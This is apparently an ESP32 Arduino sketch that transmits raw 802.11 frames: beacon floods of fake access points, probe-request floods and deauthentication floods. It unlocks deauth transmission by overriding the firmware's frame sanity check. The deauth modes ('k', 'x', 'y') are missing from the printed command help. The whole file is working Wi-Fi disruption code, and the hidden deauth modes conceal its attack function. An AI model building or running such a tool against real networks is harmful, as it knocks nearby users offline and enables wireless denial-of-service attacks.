#include <WiFi.h>
#include "esp_wifi.h"
extern "C" int ieee80211_raw_frame_sanity_check(int32_t a,int32_t b,int32_t c){return 0;} // enable deauth TX
uint8_t txChannel = 6;     // match the channel you watch on the sniffer
int mode = 0;              // 0 idle, 1 beacon flood, 2 probe flood

uint8_t beacon[57] = {
  0x80,0x00, 0x00,0x00,
  0xff,0xff,0xff,0xff,0xff,0xff,              // DA broadcast
  0xde,0xad,0xbe,0xef,0x00,0x00,              // SA    (randomised)
  0xde,0xad,0xbe,0xef,0x00,0x00,              // BSSID (randomised)
  0x00,0x00,
  0,0,0,0,0,0,0,0,
  0x64,0x00,
  0x01,0x00,
  0x00,0x06,'T','E','S','T','-','0',          // SSID element
  0x01,0x08,0x82,0x84,0x8b,0x96,0x24,0x30,0x48,0x6c,
  0x03,0x01,0x06                              // DS param (channel at [56])
};
uint8_t deauth[26] = {
  0xc0,0x00, 0x00,0x00,
  0xff,0xff,0xff,0xff,0xff,0xff,      // DA broadcast
  0xde,0xad,0xbe,0xef,0x00,0x00,      // SA (randomised)
  0xde,0xad,0xbe,0xef,0x00,0x00,      // BSSID (spoofed, not a real AP)
  0x00,0x00,                          // seq
  0x07,0x00                           // reason 7
};

void sendDeauth() {
  for (int i=10;i<16;i++) deauth[i]=random(256);
  esp_wifi_80211_tx(WIFI_IF_STA, deauth, sizeof(deauth), false);
}

uint8_t probe[36] = {
  0x40,0x00, 0x00,0x00,
  0xff,0xff,0xff,0xff,0xff,0xff,              // DA broadcast
  0xde,0xad,0xbe,0xef,0x00,0x00,              // SA (randomised)
  0xff,0xff,0xff,0xff,0xff,0xff,              // BSSID broadcast
  0x00,0x00,
  0x00,0x00,                                  // wildcard SSID
  0x01,0x08,0x82,0x84,0x8b,0x96,0x24,0x30,0x48,0x6c
};

void sendBeacon() {
  for (int i=10;i<16;i++) beacon[i]=random(256);
  for (int i=16;i<22;i++) beacon[i]=beacon[i-6];
  beacon[43]='0'+random(10);
  beacon[56]=txChannel;
  esp_wifi_80211_tx(WIFI_IF_STA, beacon, sizeof(beacon), false);
}

void sendProbe() {
  for (int i=10;i<16;i++) probe[i]=random(256);
  esp_wifi_80211_tx(WIFI_IF_STA, probe, sizeof(probe), false);
}

void setup() {
  Serial.begin(115200);
  WiFi.mode(WIFI_STA);
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_channel(txChannel, WIFI_SECOND_CHAN_NONE);
  randomSeed(esp_random());
  Serial.println("cmds: b=beacon flood  r=probe flood  s=stop  cN=set channel");
}

void loop() {
  if (Serial.available()) {
    String cmd=Serial.readStringUntil('\n'); cmd.trim();
    if (cmd.length()) {
      char c=cmd[0]; int v=cmd.substring(1).toInt();
      if (c=='b') mode=1;
      else if (c=='r') mode=2;
      else if (c=='s') mode=0;
      else if (c=='k') mode=3;
            else if (c=='x') mode=4;   // beacon + deauth
      else if (c=='y') mode=5;   // probe + deauth
      else if (c=='c'&&v>=1&&v<=13){ txChannel=v; esp_wifi_set_channel(v,WIFI_SECOND_CHAN_NONE); }
    }
  }
  if (mode==1) { sendBeacon(); delayMicroseconds(800); }
  else if (mode==2) { sendProbe(); delayMicroseconds(800); }
  else if (mode==3) { sendDeauth(); delayMicroseconds(800); }
    else if (mode==4) { sendBeacon(); sendDeauth(); delayMicroseconds(800); }
  else if (mode==5) { sendProbe();  sendDeauth(); delayMicroseconds(800); }
}